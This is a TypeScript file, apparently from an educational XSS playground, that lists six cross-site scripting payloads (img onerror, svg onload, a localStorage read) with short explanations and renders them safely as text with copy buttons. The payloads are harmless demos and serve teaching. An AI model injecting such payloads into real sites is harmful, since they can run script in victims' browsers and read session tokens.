type Payload = {
  code: string;
  description: string;
};

// De más simple a más interesante
const PAYLOADS: Payload[] = [
  {
    code: "<b>bold</b>",
    description: "HTML is being interpreted. It's not XSS yet, but it's the first symptom.",
  },
  {
    code: "<img src=x onerror=alert('XSS')>",
    description: "The classic: the image fails to load and onerror runs JavaScript.",
  },
  {
    code: "<svg onload=alert(document.domain)>",
    description: "Another tag, another event. The code runs on this page's domain.",
  },
  {
    code: "<img src=x onerror=\"document.body.style.background='crimson'\">",
    description: "A payload can modify the entire page.",
  },
  {
    code: "<img src=x onerror=\"alert(localStorage.getItem('xss-playground:roomId'))\">",
    description: "It can read what the page stores. Here it's your room; on another site it could be a session token.",
  },
  {
    code: "<script>alert(1)</script>",
    description: "This one doesn't work: innerHTML doesn't execute <script> tags. That's why real payloads use attributes like onerror.",
  },
];

async function copyToClipboard(text: string, button: HTMLButtonElement): Promise<void> {
  try {
    await navigator.clipboard.writeText(text);
    button.textContent = "Copied";
  } catch {
    button.textContent = "Couldn't copy";
  }
  setTimeout(() => {
    button.textContent = "Copy";
  }, 1500);
}

// Los payloads se muestran con textContent: escritos como HTML se ejecutarían en la propia barra
export function renderPayloads(list: HTMLElement): void {
  for (const payload of PAYLOADS) {
    const code = document.createElement("code");
    code.textContent = payload.code;

    const copyBtn = document.createElement("button");
    copyBtn.type = "button";
    copyBtn.className = "copy-btn";
    copyBtn.textContent = "Copy";
    copyBtn.addEventListener("click", () => copyToClipboard(payload.code, copyBtn));

    const description = document.createElement("p");
    description.textContent = payload.description;

    const item = document.createElement("li");
    item.className = "payload";
    item.append(code, copyBtn, description);
    list.append(item);
  }
}
